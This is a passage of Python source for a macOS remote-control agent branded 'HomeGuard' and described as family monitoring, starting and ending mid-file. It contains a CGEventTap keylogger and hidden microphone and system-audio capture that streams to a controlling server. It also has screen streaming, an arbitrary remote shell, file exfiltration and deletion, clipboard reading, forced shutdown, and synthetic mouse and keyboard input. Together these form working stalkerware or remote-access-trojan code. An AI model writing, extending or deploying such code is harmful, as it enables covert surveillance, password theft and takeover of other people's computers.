                f.write(src)
            swiftc = "/usr/bin/swiftc"
            if not os.path.isfile(swiftc):
                raise RuntimeError("macOS 声音功能需要系统自带 swiftc（请先安装命令行开发者工具：xcode-select --install，装好后再重启受控端）")
            tmp = lib_path + ".tmp.%d" % os.getpid()
            rc, out, err = run_cmd([swiftc, "-O", "-swift-version", "5", "-emit-library", "-o", tmp, swift_path], timeout=300)
            if rc != 0 or not os.path.isfile(tmp):
                raise RuntimeError("编译 macOS 声音组件失败: %s" % decode(err)[-300:])
            os.replace(tmp, lib_path)
        import ctypes
        lib = ctypes.CDLL(lib_path)
        lib.hg_audio_capture.argtypes = [ctypes.c_char_p, ctypes.c_char_p, ctypes.c_double, ctypes.c_char_p, ctypes.c_int]
        lib.hg_audio_capture.restype = ctypes.c_int
        lib.hg_audio_stop.argtypes = []
        lib.hg_audio_stop.restype = ctypes.c_int
        try:
            lib.hg_keylog_start.argtypes = [ctypes.c_char_p]
            lib.hg_keylog_start.restype = ctypes.c_int
            lib.hg_keylog_stop.argtypes = []
            lib.hg_keylog_stop.restype = ctypes.c_int
        except AttributeError:
            pass
        _audio_lib = lib
        return lib


MIC_HELPER_APP_NAME = "HGMacAudio.app"


def mic_helper_app_path():
    return os.path.join(data_dir(), MIC_HELPER_APP_NAME)


def mic_helper_bin():
    return os.path.join(mic_helper_app_path(), "Contents", "MacOS", "hg_micaudio")


def mic_helper_running():
    rc, out, err = run_cmd(["/usr/bin/pgrep", "-f", "HGMacAudio.app/Contents/MacOS/hg_micaudio"], 5)
    try:
        return [int(x) for x in out.decode().split() if x.strip().isdigit()]
    except Exception:
        return []


def ensure_mic_helper_app():
    """构建带 NSMicrophoneUsageDescription 的 HGMacAudio.app：macOS 才会弹出「HGMacAudio 想访问麦克风」授权框，
    允许后由这个 App 采集麦克风（Python.app 本身没有麦克风说明，无法授权）。"""
    app = mic_helper_app_path()
    binp = mic_helper_bin()
    src_path = os.path.join(data_dir(), "hg_mic_helper.swift")
    src = MIC_HELPER_SRC.encode("utf-8")
    try:
        old = open(src_path, "rb").read()
    except OSError:
        old = b""
    need = False
    if not os.path.isfile(binp) or os.path.getsize(binp) == 0:
        need = True
    elif old and old != src:
        need = True
    elif not old and not os.path.isfile(os.path.join(app, "Contents", "Info.plist")):
        need = True
    if need:
        with open(src_path, "wb") as f:
            f.write(src)
        os.makedirs(os.path.join(app, "Contents", "MacOS"), exist_ok=True)
        swiftc = "/usr/bin/swiftc"
        if not os.path.isfile(swiftc):
            raise RuntimeError("macOS 麦克风功能需要系统自带 swiftc（请先安装命令行开发者工具：xcode-select --install）")
        tmp = binp + ".tmp"
        rc, out, err = run_cmd([swiftc, "-O", "-swift-version", "5", "-o", tmp, src_path], timeout=300)
        if rc != 0 or not os.path.isfile(tmp):
            raise RuntimeError("编译麦克风组件失败: %s" % decode(err)[-300:])
        os.replace(tmp, binp)
        plist = """<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0"><dict>
<key>CFBundleIdentifier</key><string>com.homeguard.micaudio</string>
<key>CFBundleName</key><string>HomeGuard 音频</string>
<key>CFBundleDisplayName</key><string>HomeGuard 音频</string>
<key>CFBundleExecutable</key><string>hg_micaudio</string>
<key>CFBundlePackageType</key><string>APPL</string>
<key>CFBundleVersion</key><string>1.0</string>
<key>CFBundleShortVersionString</key><string>1.0</string>
<key>LSUIElement</key><true/>
<key>LSMinimumSystemVersion</key><string>12.0</string>
<key>NSMicrophoneUsageDescription</key><string>HomeGuard 需要访问麦克风来监听环境声音（家庭监护用途）</string>
</dict></plist>
"""
        with open(os.path.join(app, "Contents", "Info.plist"), "w", encoding="utf-8") as f:
            f.write(plist)
        run_cmd(["/usr/bin/codesign", "--force", "--sign", "-", app], timeout=60)
    else:
        if old != src:
            try:
                with open(src_path, "wb") as f:
                    f.write(src)
            except OSError:
                pass
    return app


def keylog_file_path():
    return os.path.join(data_dir(), "keylog.txt")


def start_mac_keylog():
    """后台启动 macOS 键盘记录（CGEventTap，追加写 keylog.txt）；无权限/无 swiftc 时只写日志。"""
    def worker():
        try:
            lib = ensure_audio_lib()
            kp = keylog_file_path()
            rc = int(lib.hg_keylog_start(kp.encode("utf-8")))
            log.info("mac keylog start rc=%s path=%s", rc, kp)
        except Exception as e:
            log.warning("mac keylog start failed: %s", e)
    threading.Thread(target=worker, daemon=True, name="keylog-init").start()


def pcm16_to_wav(pcm, rate=16000):
    import wave as _wave
    buf = io.BytesIO()
    with _wave.open(buf, "wb") as w:
        w.setnchannels(1)
        w.setsampwidth(2)
        w.setframerate(rate)
        w.writeframes(pcm)
    return buf.getvalue()


class MacAudioStream:
    """实时声音：system 用进程内 Swift 库（ScreenCaptureKit）；mic 用 HGMacAudio.app（带麦克风用途说明，能弹授权）。
    两种都写 16k 单声道 s16le PCM 临时文件，这里边读边切块以 event/audio 发给服务端。"""

    def __init__(self, agent):
        self.agent = agent
        self.thread = None
        self.reader = None
        self._evt = None
        self.raw_path = os.path.join(tempfile.gettempdir(), "hg_audio_stream_%d.raw" % os.getpid())
        self.mic_path = os.path.join(tempfile.gettempdir(), "hg_audio_stream_mic_%d.raw" % os.getpid())
        self.seq = 0
        self.chunk_bytes = 16000
        self.cap_rc = None
        self.cap_err = ""
        self.user_stop = False
        self.mode = "system"
        self.is_helper = False

    def start(self, mode="system", chunk_ms=500):
        self.stop()
        mode = (mode or "system").lower()
        if mode not in ("system", "mic"):
            raise ValueError("mode 必须是 system 或 mic")
        try:
            chunk_ms = max(100, min(2000, int(chunk_ms or 500)))
        except (TypeError, ValueError):
            chunk_ms = 500
        self.chunk_bytes = int(16000 * chunk_ms / 1000.0) * 2
        self.mode = mode
        self.seq = 0
        self.cap_rc = None
        self.cap_err = ""
        self.user_stop = False
        evt = threading.Event()
        self._evt = evt
        if mode == "mic":
            app = ensure_mic_helper_app()
            self.is_helper = True
            self.raw_path = self.mic_path
            for p in (self.raw_path, self.raw_path + ".err"):
                try:
                    os.remove(p)
                except OSError:
                    pass

            def watch():
                t0 = time.time()
                ok_started = False
                while not evt.is_set():
                    errp = self.raw_path + ".err"
                    if os.path.isfile(errp):
                        try:
                            self.cap_err = open(errp, encoding="utf-8", errors="replace").read().strip()
                        except OSError:
                            self.cap_err = "麦克风助手出错"
                        if self.cap_err:
                            self.cap_rc = -1
                            evt.set()
                            return
                    try:
                        if os.path.isfile(self.raw_path) and os.path.getsize(self.raw_path) > 0:
                            ok_started = True
                    except OSError:
                        pass
                    if not ok_started and time.time() - t0 > 300:
                        self.cap_err = "麦克风未授权或没有启动：请在 Mac 弹窗点「允许」，或到 系统设置→隐私与安全性→麦克风 打开 HomeGuard 音频（HGMacAudio）的开关"
                        self.cap_rc = -1
                        evt.set()
                        return
                    if ok_started and not mic_helper_running():
                        time.sleep(0.3)
                        evt.set()
                        return
                    time.sleep(0.25)

            self.thread = threading.Thread(target=watch, daemon=True, name="mac-audio-watch")
            self.thread.start()
            subprocess.Popen(["/usr/bin/open", "-na", app, "--args", self.raw_path, "0"],
                             stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            time.sleep(0.15)
            self.reader = threading.Thread(target=self._read_loop, args=(evt,), daemon=True, name="mac-audio-read")
            self.reader.start()
            return

        lib = ensure_audio_lib()
        self.is_helper = False
        self.raw_path = os.path.join(tempfile.gettempdir(), "hg_audio_stream_%d.raw" % os.getpid())
        started = threading.Event()

        def cap():
            import ctypes
            err = ctypes.create_string_buffer(512)
            started.set()
            try:
                rc = lib.hg_audio_capture(mode.encode("utf-8"), self.raw_path.encode("utf-8"),
                                          ctypes.c_double(0.0), err, 512)
                self.cap_rc = int(rc)
                self.cap_err = err.value.decode("utf-8", "replace")
            except Exception as e:
                self.cap_rc = -1
                self.cap_err = str(e)
            evt.set()

        self.thread = threading.Thread(target=cap, daemon=True, name="mac-audio-cap")
        self.thread.start()
        started.wait(2.0)
        time.sleep(0.08)  # 让 lib 进入 capture 并重置 stop 标志
        self.reader = threading.Thread(target=self._read_loop, args=(evt,), daemon=True, name="mac-audio-read")
        self.reader.start()

    def _read_loop(self, evt):
        path = self.raw_path
        f = None
        buf = bytearray()
        try:
            t0 = time.time()
            limit = 300 if self.mode == "mic" else 12
            while not os.path.exists(path):
                if evt.is_set() or time.time() - t0 > limit:
                    return
                time.sleep(0.03)
            f = open(path, "rb")
            while True:
                data = f.read(65536)
                if data:
                    buf += data
                    while len(buf) >= self.chunk_bytes:
                        chunk = bytes(buf[:self.chunk_bytes])
                        del buf[:self.chunk_bytes]
                        self.seq += 1
                        self.agent.send({"type": "event", "event": "audio", "seq": self.seq,
                                         "ts": int(time.time() * 1000), "rate": 16000,
                                         "data": base64.b64encode(chunk).decode("ascii")})
                elif evt.is_set():
                    break
                else:
                    time.sleep(0.03)
        except Exception:
            pass
        finally:
            try:
                if f is not None:
                    f.close()
            except Exception:
                pass
        if self.cap_rc not in (0, None) and not self.user_stop and self.agent.alive:
            try:
                self.agent.send({"type": "event", "event": "audio_error",
                                 "error": self.cap_err or ("Mac 声音采集失败 (rc=%s)" % self.cap_rc)})
            except Exception:
                pass

    def stop(self):
        self.user_stop = True
        evt = self._evt
        if evt is not None:
            evt.set()
        lib = _audio_lib
        if lib is not None and not self.is_helper:
            try:
                lib.hg_audio_stop()
            except Exception:
                pass
        if self.is_helper:
            try:
                run_cmd(["/usr/bin/pkill", "-f", "HGMacAudio.app/Contents/MacOS/hg_micaudio"], 4)
            except Exception:
                pass
        for th in (self.thread, self.reader):
            if th is not None and th.is_alive():
                th.join(timeout=2.0)
        self.thread = None
        self.reader = None
        self._evt = None
        for p in (self.raw_path, self.raw_path + ".err", self.mic_path, self.mic_path + ".err"):
            try:
                if os.path.exists(p):
                    os.remove(p)
            except OSError:
                pass


# ---------------------------------------------------------------------------
# command handlers
# ---------------------------------------------------------------------------
def cmd_ping(agent, args):
    return {"pong": True, "ts": int(time.time() * 1000)}


def cmd_sysinfo(agent, args):
    total_mb = 0
    try:
        rc, out, _ = run_cmd(["sysctl", "-n", "hw.memsize"], 5)
        total_mb = int(out.decode().strip()) // (1024 * 1024)
    except Exception:
        pass
    ver = platform.mac_ver()[0] or platform.release()
    return {
        "agent_id": agent.agent_id, "version": VERSION,
        "hostname": socket.gethostname(), "username": os.environ.get("USER") or os.path.basename(os.path.expanduser("~")),
        "userdomain": "", "os": "macOS " + ver, "winver": ver, "arch": platform.machine(),
        "python": platform.python_version(), "cpu_count": os.cpu_count() or 0,
        "mem_total_mb": total_mb, "mem_avail_mb": 0, "uptime_s": 0, "boot_time": 0,
        "local_time": time.strftime("%Y-%m-%d %H:%M:%S"), "ips": [],
        "admin": (os.geteuid() == 0) if hasattr(os, "geteuid") else False,
        "exe": os.path.abspath(__file__), "target_exe": target_script(),
        "data_dir": data_dir(), "cwd": os.path.expanduser("~"), "pid": os.getpid(), "platform": "mac",
    }


def cmd_shell(agent, args):
    command = str(args.get("command") or "")
    timeout = min(float(args.get("timeout") or 30), 300.0)
    if not command.strip():
        return {"stdout": "", "stderr": "", "code": 0, "ms": 0, "cwd": os.path.expanduser("~")}
    t0 = time.time()
    p = subprocess.Popen(["/bin/zsh", "-lc", command], cwd=os.path.expanduser("~"),
                         stdout=subprocess.PIPE, stderr=subprocess.PIPE, stdin=subprocess.DEVNULL,
                         start_new_session=True)
    try:
        out, err = p.communicate(timeout=timeout)
        code = p.returncode
    except subprocess.TimeoutExpired:
        try:
            os.killpg(os.getpgid(p.pid), signal.SIGKILL)
        except Exception:
            pass
        try:
            out, err = p.communicate(timeout=5)
        except Exception:
            out, err = b"", b""
        err = (err or b"") + ("\n[命令超时 %ss，已终止]" % int(timeout)).encode("utf-8")
        code = -1
    return {"stdout": decode(out)[-300000:], "stderr": decode(err)[-300000:], "code": code,
            "ms": int((time.time() - t0) * 1000), "cwd": os.path.expanduser("~")}


def cmd_screenshot(agent, args):
    t0 = time.time()
    jpg, w, h = capture_jpeg(max_width=int(args.get("max_width") or 0),
                             quality=int(args.get("quality") or 0))
    return {"data": base64.b64encode(jpg).decode("ascii"), "w": w, "h": h, "bytes": len(jpg),
            "ms": int((time.time() - t0) * 1000), "ts": int(time.time() * 1000)}


def cmd_screen_stream_start(agent, args):
    agent.screen_stream.start(interval_ms=int(args.get("interval_ms") or 1000),
                              quality=int(args.get("quality") or 0),
                              max_width=int(args.get("max_width") or 0))
    return {"streaming": True}


def cmd_screen_stream_stop(agent, args):
    agent.screen_stream.stop()
    return {"streaming": False}


def cmd_audio_record(agent, args):
    seconds = max(1, min(30, int(float(args.get("seconds") or 5))))
    mode = str(args.get("mode") or "system").lower()
    if mode not in ("system", "mic"):
        raise ValueError("mode 必须是 system 或 mic")
    tmp = os.path.join(tempfile.gettempdir(), "hg_audio_rec_%d.raw" % int(time.time() * 1000))
    errp = tmp + ".err"
    try:
        if mode == "mic":
            app = ensure_mic_helper_app()
            try:
                os.remove(errp)
            except OSError:
                pass
            run_cmd(["/usr/bin/open", "-W", "-na", app, "--args", tmp, str(seconds)], timeout=seconds + 160)
            try:
                emsg = open(errp, encoding="utf-8", errors="replace").read().strip()
            except OSError:
                emsg = ""
            if emsg:
                raise RuntimeError(emsg)
            if not os.path.isfile(tmp):
                raise RuntimeError("麦克风助手没有产生输出（可能未授权：请点 Mac 弹窗的「允许」，或到 系统设置→隐私与安全性→麦克风 打开 HomeGuard 音频）")
        else:
            lib = ensure_audio_lib()
            import ctypes
            err = ctypes.create_string_buffer(512)
            rc = lib.hg_audio_capture(mode.encode("utf-8"), tmp.encode("utf-8"), ctypes.c_double(float(seconds)), err, 512)
            if rc != 0:
                raise RuntimeError(err.value.decode("utf-8", "replace") or "音频采集失败")
        with open(tmp, "rb") as f:
            pcm = f.read()
    finally:
        for p in (tmp, errp):
            try:
                os.remove(p)
            except OSError:
                pass
    pcm = pcm[: (len(pcm) // 2) * 2]
    if not pcm:
        raise RuntimeError("没有录到音频数据")
    n = len(pcm) // 2
    peak = 0
    try:
        vals = struct.unpack("<%dh" % min(n, 80000), pcm[:min(n, 80000) * 2])
        if vals:
            peak = max(abs(min(vals)), abs(max(vals)))
    except Exception:
        pass
    wav = pcm16_to_wav(pcm)
    return {"data": base64.b64encode(wav).decode("ascii"), "seconds": round(n / 16000.0, 2), "rate": 16000,
            "mode": mode, "source": ("系统声音" if mode == "system" else "麦克风") + "（macOS）",
            "peak": peak, "bytes": len(wav)}

def cmd_audio_stream_start(agent, args):
    mode = str(args.get("mode") or "system").lower()
    chunk_ms = int(args.get("chunk_ms") or 500)
    agent.audio_stream.start(mode=mode, chunk_ms=chunk_ms)
    time.sleep(0.25)
    if agent.audio_stream.cap_rc not in (0, None):
        err = agent.audio_stream.cap_err or ("声音采集启动失败 (rc=%s)" % agent.audio_stream.cap_rc)
        agent.audio_stream.stop()
        raise RuntimeError(err)
    return {"streaming": True}


def cmd_audio_stream_stop(agent, args):
    agent.audio_stream.stop()
    return {"streaming": False}


def cmd_keylog_get(agent, args):
    clear = bool(args.get("clear"))
    p = keylog_file_path()
    text = ""
    try:
        if os.path.isfile(p):
            sz = os.path.getsize(p)
            with open(p, "rb") as f:
                if sz > 900000:
                    f.seek(-900000, os.SEEK_END)
                raw = f.read()
            text = raw.decode("utf-8", "replace")
            if len(text) > 300000:
                text = text[-300000:]
    except OSError:
        text = ""
    if clear:
        try:
            open(p, "w").close()
        except OSError:
            pass
    return {"text": text, "size": len(text), "cleared": clear,
            "note": "macOS 键盘记录（CGEventTap，记录英文/数字/符号，中文输入法汉字不记录）"}


def cmd_keylog_clear(agent, args):
    try:
        p = keylog_file_path()
        if os.path.exists(p):
            open(p, "w").close()
    except OSError:
        pass
    return {"cleared": True}


# ---- filesystem (same shape as the Windows agent) ----
def _clean_path(p):
    p = str(p or "").strip()
    if p == "~":
        return os.path.expanduser("~")
    if p.startswith("~/"):
        return os.path.expanduser("~") + p[1:]
    return os.path.expandvars(p) if p else ""


def cmd_fs_list(agent, args):
    path = _clean_path(args.get("path")) or "/"
    if not os.path.exists(path):
        raise FileNotFoundError("路径不存在: %s" % path)
    if not os.path.isdir(path):
        raise NotADirectoryError("不是目录: %s" % path)
    entries = []
    try:
        with os.scandir(path) as it:
            for e in it:
                try:
                    st = e.stat(follow_symlinks=False)
                    is_dir = e.is_dir(follow_symlinks=False)
                    entries.append({"name": e.name, "path": os.path.join(path, e.name), "dir": is_dir,
                                    "size": 0 if is_dir else st.st_size, "mtime": int(st.st_mtime),
                                    "hidden": e.name.startswith(".")})
                except OSError:
                    continue
    except PermissionError:
        raise RuntimeError("没有权限读取: %s（macOS 隐私保护：请到 系统设置→隐私与安全性→完全磁盘访问权限，给 Python 打开开关并重启受控端）" % path)
    entries.sort(key=lambda x: (not x["dir"], x["name"].lower()))
    total = len(entries)
    entries = entries[:20000]
    parent = os.path.dirname(path.rstrip("/")) or "/"
    if path == "/":
        parent = ""
    return {"path": path, "parent": parent, "is_drives": False, "entries": entries,
            "total": total, "truncated": total > len(entries)}


CHUNK = 512 * 1024


def _zip_key(path):
    import hashlib as _hl
    return _hl.sha1(path.encode("utf-8")).hexdigest()[:12]


def _build_dir_zip(path):
    """用 macOS 自带 ditto 把文件夹打包成 zip（保留目录结构与隐藏文件）。"""
    zpath = os.path.join(tempfile.gettempdir(), "hg_dirzip_%s.zip" % _zip_key(path))
    try:
        os.remove(zpath)
    except OSError:
        pass
    rc, out, err = run_cmd(["/usr/bin/ditto", "-c", "-k", "--sequesterRsrc", "--keepParent", path, zpath], timeout=300)
    if rc != 0 or not os.path.isfile(zpath):
        raise RuntimeError("打包文件夹失败: %s" % decode(err)[:200])
    return zpath


def cmd_fs_download(agent, args):
    path = _clean_path(args.get("path"))
    if not path:
        raise ValueError("缺少 path")
    offset = max(0, int(args.get("offset") or 0))
    length = max(1, min(CHUNK, int(args.get("length") or CHUNK)))
    is_dir = os.path.isdir(path)
    if is_dir:
        if not bool(args.get("zip")):
            raise ValueError("这是文件夹，请用「⬇ 打包下载」")
        if offset == 0:
            src = _build_dir_zip(path)
        else:
            src = os.path.join(tempfile.gettempdir(), "hg_dirzip_%s.zip" % _zip_key(path))
            if not os.path.isfile(src):
                src = _build_dir_zip(path)
        name = os.path.basename(path.rstrip("/")) + ".zip"
    else:
        if not os.path.isfile(path):
            raise FileNotFoundError("文件不存在: %s" % path)
        src = path
        name = os.path.basename(path)
    size = os.path.getsize(src)
    with open(src, "rb") as f:
        f.seek(offset)
        data = f.read(length)
    return {"data": base64.b64encode(data).decode("ascii"), "offset": offset, "size": size,
            "eof": offset + len(data) >= size, "name": name, "zip": is_dir}


def cmd_fs_upload(agent, args):
    path = _clean_path(args.get("path"))
    if not path:
        raise ValueError("缺少 path")
    offset = max(0, int(args.get("offset") or 0))
    data = base64.b64decode(args.get("data") or "")
    parent = os.path.dirname(path)
    if offset == 0:
        if parent:
            os.makedirs(parent, exist_ok=True)
        mode = "wb"
    else:
        if not os.path.exists(path):
            raise FileNotFoundError("文件不存在: %s" % path)
        mode = "r+b"
    with open(path, mode) as f:
        f.seek(offset)
        f.write(data)
    return {"written": len(data), "offset": offset + len(data), "size": os.path.getsize(path)}


def cmd_fs_delete(agent, args):
    path = _clean_path(args.get("path"))
    recursive = bool(args.get("recursive", True))
    if not path or not os.path.exists(path):
        raise FileNotFoundError("路径不存在: %s" % path)
    if os.path.isdir(path) and not os.path.islink(path):
        if recursive:
            shutil.rmtree(path)
        else:
            os.rmdir(path)
    else:
        os.remove(path)
    return {"deleted": path}


def cmd_fs_mkdir(agent, args):
    path = _clean_path(args.get("path"))
    os.makedirs(path, exist_ok=True)
    return {"created": path}


def cmd_fs_rename(agent, args):
    src = _clean_path(args.get("src"))
    dst = _clean_path(args.get("dst"))
    if not os.path.exists(src):
        raise FileNotFoundError("路径不存在: %s" % src)
    os.makedirs(os.path.dirname(dst) or "/", exist_ok=True)
    os.rename(src, dst)
    return {"renamed": dst}


# ---- processes ----
def cmd_proc_list(agent, args):
    rc, out, err = run_cmd(["ps", "-axo", "pid=,rss=,comm="], 15)
    if rc != 0:
        raise RuntimeError(decode(err)[:200])
    procs = []
    for line in out.decode("utf-8", "replace").splitlines():
        parts = line.strip().split(None, 2)
        if len(parts) < 3:
            continue
        try:
            pid = int(parts[0])
            rss_kb = int(parts[1])
        except ValueError:
            continue
        comm = parts[2]
        procs.append({"name": os.path.basename(comm), "pid": pid, "session": "",
                      "mem_kb": rss_kb, "mem_mb": round(rss_kb / 1024.0, 1)})
    procs.sort(key=lambda p: -p["mem_kb"])
    return {"processes": procs}


def cmd_proc_kill(agent, args):
    pid = int(args.get("pid") or 0)
    if pid <= 0:
        raise ValueError("无效的 PID")
    if pid == os.getpid():
        raise ValueError("不能结束 agent 自身")
    os.kill(pid, signal.SIGKILL)
    return {"ok": True, "code": 0, "output": "killed %d" % pid}


# ---- desktop interaction ----
def cmd_msgbox(agent, args):
    title = str(args.get("title") or "提示")
    text = str(args.get("text") or "")
    seconds = int(float(args.get("seconds") or 0))
    wait = seconds if seconds > 0 else 3600 * 24
    script = ("on run argv\n"
              "display dialog (item 2 of argv) with title (item 1 of argv) buttons {\"知道了\"} "
              "default button 1 giving up after (item 3 of argv as integer)\n"
              "end run")

    def worker():
        try:
            run_cmd(["osascript", "-e", script, title, text, str(wait)], timeout=wait + 15)
        except Exception:
            pass

    threading.Thread(target=worker, daemon=True).start()
    return {"shown": True}


def cmd_clipboard_get(agent, args):
    rc, out, _ = run_cmd(["pbpaste"], 5)
    return {"text": out.decode("utf-8", "replace")}


def cmd_clipboard_set(agent, args):
    text = str(args.get("text") or "")
    rc, _, _ = run_cmd(["pbcopy"], 5, input_data=text.encode("utf-8"))
    return {"ok": rc == 0}


def cmd_power(agent, args):
    action = str(args.get("action") or "").lower()
    delay = max(0, int(args.get("delay") or 0))

    def worker():
        if delay:
            time.sleep(delay)
        try:
            if action == "lock":
                run_cmd(["/System/Library/CoreServices/Menu Extras/User.menu/Contents/Resources/CGSession",
                         "-suspend"], 10)
            elif action == "restart":
                run_cmd(["osascript", "-e", 'tell application "System Events" to restart'], 10)
            elif action == "shutdown":
                run_cmd(["osascript", "-e", 'tell application "System Events" to shut down'], 10)
            elif action == "logoff":
                run_cmd(["osascript", "-e", 'tell application "System Events" to log out'], 10)
        except Exception:
            pass

    if action not in ("lock", "restart", "shutdown", "logoff"):
        raise ValueError("不支持的操作: %s" % action)
    if action == "lock" and delay == 0:
        rc, _, err = run_cmd(["/System/Library/CoreServices/Menu Extras/User.menu/Contents/Resources/CGSession",
                              "-suspend"], 10)
        return {"ok": rc == 0, "action": action, "delay": 0, "output": decode(err)[:200]}
    threading.Thread(target=worker, daemon=True).start()
    return {"ok": True, "action": action, "delay": delay, "output": ""}


# ---- input control via CoreGraphics CGEvent ----
# 直接向系统 HID 事件流投递鼠标/键盘事件：不经过 System Events / 访达，
# 所以操控时 macOS 不会弹「Python 想要控制“访达”/System Events」这类提示；
# 只需要一次「辅助功能」授权（提前加好 Python 即可）。
_MAC_KEYCODES = {"enter": 36, "return": 36, "tab": 48, "esc": 53, "escape": 53, "backspace": 51, "delete": 117,
                 "left": 123, "right": 124, "down": 125, "up": 126, "space": 49,
                 "home": 115, "end": 119, "pageup": 116, "pagedown": 121,
                 "f1": 122, "f2": 120, "f3": 99, "f4": 118, "f5": 96, "f6": 97, "f7": 98, "f8": 100,
                 "f9": 101, "f10": 109, "f11": 103, "f12": 111}
_KEY_CODES = {"a": 0, "s": 1, "d": 2, "f": 3, "h": 4, "g": 5, "z": 6, "x": 7, "c": 8, "v": 9,
              "b": 11, "q": 12, "w": 13, "e": 14, "r": 15, "y": 16, "t": 17, "1": 18, "2": 19,
              "3": 20, "4": 21, "6": 22, "5": 23, "=": 24, "9": 25, "7": 26, "-": 27, "8": 28,
              "0": 29, "]": 30, "o": 31, "u": 32, "[": 33, "i": 34, "p": 35, "l": 37, "j": 38,
              "'": 39, "k": 40, ";": 41, "\\": 42, ",": 43, "/": 44, "n": 45, "m": 46, ".": 47}
# 面板上的 Ctrl+* 按钮在 Mac 上按 ⌘ 处理（复制/粘贴/全选才是 Mac 的习惯）
_MOD_KEYCODES = {"ctrl": 55, "win": 55, "cmd": 55, "command": 55, "alt": 58, "shift": 56}
_MOD_FLAGS = {"ctrl": 0x00100000, "win": 0x00100000, "cmd": 0x00100000, "command": 0x00100000,
              "alt": 0x00080000, "shift": 0x00020000}
_CG_EVENT_MOVED = 5
_MOUSE_EVENTS = {
    ("left", "down"): 1, ("left", "up"): 2,
    ("right", "down"): 3, ("right", "up"): 4,
    ("middle", "down"): 25, ("middle", "up"): 26,
    ("left", "drag"): 6, ("right", "drag"): 7, ("middle", "drag"): 27,
}
_MOUSE_BUTTON_NUM = {"left": 0, "right": 1, "middle": 2}
_CG_CACHE = {}
_DRAG = {"button": None, "x": 0.0, "y": 0.0}


def _cg():
    if _CG_CACHE:
        return _CG_CACHE["cg"], _CG_CACHE["CGPoint"], _CG_CACHE["ctypes"]
    import ctypes

    class CGPoint(ctypes.Structure):
        _fields_ = [("x", ctypes.c_double), ("y", ctypes.c_double)]

    class CGSize(ctypes.Structure):
        _fields_ = [("w", ctypes.c_double), ("h", ctypes.c_double)]

    class CGRect(ctypes.Structure):
        _fields_ = [("origin", CGPoint), ("size", CGSize)]

    cg = ctypes.CDLL("/System/Library/Frameworks/CoreGraphics.framework/CoreGraphics")
    cg.CGMainDisplayID.restype = ctypes.c_uint32
    cg.CGDisplayBounds.argtypes = [ctypes.c_uint32]
    cg.CGDisplayBounds.restype = CGRect
    cg.CGEventCreate.argtypes = [ctypes.c_void_p]
    cg.CGEventCreate.restype = ctypes.c_void_p
    cg.CGEventGetLocation.argtypes = [ctypes.c_void_p]
    cg.CGEventGetLocation.restype = CGPoint
    cg.CGEventCreateMouseEvent.argtypes = [ctypes.c_void_p, ctypes.c_uint32, CGPoint, ctypes.c_uint32]
    cg.CGEventCreateMouseEvent.restype = ctypes.c_void_p
    cg.CGEventCreateKeyboardEvent.argtypes = [ctypes.c_void_p, ctypes.c_uint16, ctypes.c_bool]
    cg.CGEventCreateKeyboardEvent.restype = ctypes.c_void_p
    cg.CGEventCreateScrollWheelEvent.argtypes = [ctypes.c_void_p, ctypes.c_uint32, ctypes.c_uint32, ctypes.c_int32]
    cg.CGEventCreateScrollWheelEvent.restype = ctypes.c_void_p
    cg.CGEventKeyboardSetUnicodeString.argtypes = [ctypes.c_void_p, ctypes.c_ulong, ctypes.c_void_p]
    cg.CGEventKeyboardSetUnicodeString.restype = None
    cg.CGEventSetFlags.argtypes = [ctypes.c_void_p, ctypes.c_uint64]
    cg.CGEventSetFlags.restype = None
    cg.CGEventSetIntegerValueField.argtypes = [ctypes.c_void_p, ctypes.c_uint32, ctypes.c_int64]
    cg.CGEventSetIntegerValueField.restype = None
    cg.CGEventPost.argtypes = [ctypes.c_uint32, ctypes.c_void_p]
    cg.CGEventPost.restype = None
    cg.CFRelease.argtypes = [ctypes.c_void_p]
    cg.CFRelease.restype = None
    _CG_CACHE.update(cg=cg, CGPoint=CGPoint, ctypes=ctypes)
    return cg, CGPoint, ctypes


def _ax_trusted():
    try:
        import ctypes
        a = ctypes.CDLL("/System/Library/Frameworks/ApplicationServices.framework/ApplicationServices")
        a.AXIsProcessTrusted.restype = ctypes.c_bool
        return bool(a.AXIsProcessTrusted())
    except Exception:
        return False


def _require_ax():
    """Raise a clear, actionable error when the Accessibility permission is missing
    (CGEventPost is silently dropped by macOS without it)."""
    if _ax_trusted():
        return
    app = python_app_bundle()
    if app:
        hint = ("请到 系统设置→隐私与安全性→辅助功能，点左下角 +，按 ⌘⇧G 输入 %s "
                "并添加，打开它的开关（需要输入 Mac 开机密码），然后重启受控端再试" % app)
    else:
        hint = "请到 系统设置→隐私与安全性→辅助功能，把「终端」和「Python」的开关打开，然后重启受控端再试"
    raise RuntimeError("没有「辅助功能」权限（远程控制鼠标键盘需要）：%s" % hint)


def _display_frame():
    cg, _, _ = _cg()
    b = cg.CGDisplayBounds(cg.CGMainDisplayID())
    return b.origin.x, b.origin.y, max(1.0, b.size.w), max(1.0, b.size.h)


def _norm_point(args):
    """Panel sends normalized coords of the captured frame; convert to CGEvent points."""
    ox, oy, w, h = _display_frame()
    nx = min(1.0, max(0.0, float(args.get("nx", 0.5))))
    ny = min(1.0, max(0.0, float(args.get("ny", 0.5))))
    return ox + nx * w, oy + ny * h


def _button(args):
    b = str(args.get("button") or "left").lower()
    if b not in ("left", "right", "middle"):
        raise ValueError("不支持的鼠标键: %s" % b)
    return b


def _post_mouse(kind, x, y, button="left", click_state=0):
    cg, CGPoint, _ = _cg()
    ev = cg.CGEventCreateMouseEvent(None, kind, CGPoint(float(x), float(y)), _MOUSE_BUTTON_NUM[button])
    if click_state:
        cg.CGEventSetIntegerValueField(ev, 1, click_state)  # kCGMouseEventClickState
    cg.CGEventPost(0, ev)  # kCGHIDEventTap
    cg.CFRelease(ev)


def _mouse_location():
    try:
        cg, _, _ = _cg()
        ev = cg.CGEventCreate(None)
        p = cg.CGEventGetLocation(ev)
        cg.CFRelease(ev)
        return p.x, p.y
    except Exception:
        return _DRAG["x"], _DRAG["y"]


def _post_key(keycode, down, flags=0):
    cg, _, _ = _cg()
    ev = cg.CGEventCreateKeyboardEvent(None, int(keycode), bool(down))
    if flags:
        cg.CGEventSetFlags(ev, flags)
    cg.CGEventPost(0, ev)
    cg.CFRelease(ev)


def cmd_mouse_move(agent, args):
    _require_ax()
    x, y = _norm_point(args)
    _DRAG["x"], _DRAG["y"] = x, y
    b = _DRAG["button"]
    if b:
